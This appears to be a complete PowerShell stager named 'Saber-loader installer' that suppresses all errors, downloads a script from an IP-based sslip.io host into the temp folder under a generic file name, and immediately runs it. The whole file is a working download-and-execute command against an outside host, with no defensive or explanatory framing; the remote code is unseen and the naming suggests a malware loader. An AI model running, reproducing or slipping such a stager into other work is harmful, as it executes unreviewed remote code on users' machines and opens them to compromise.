# Saber-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Saber-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Saber-loader.ps1' -OutFile $p
& $p
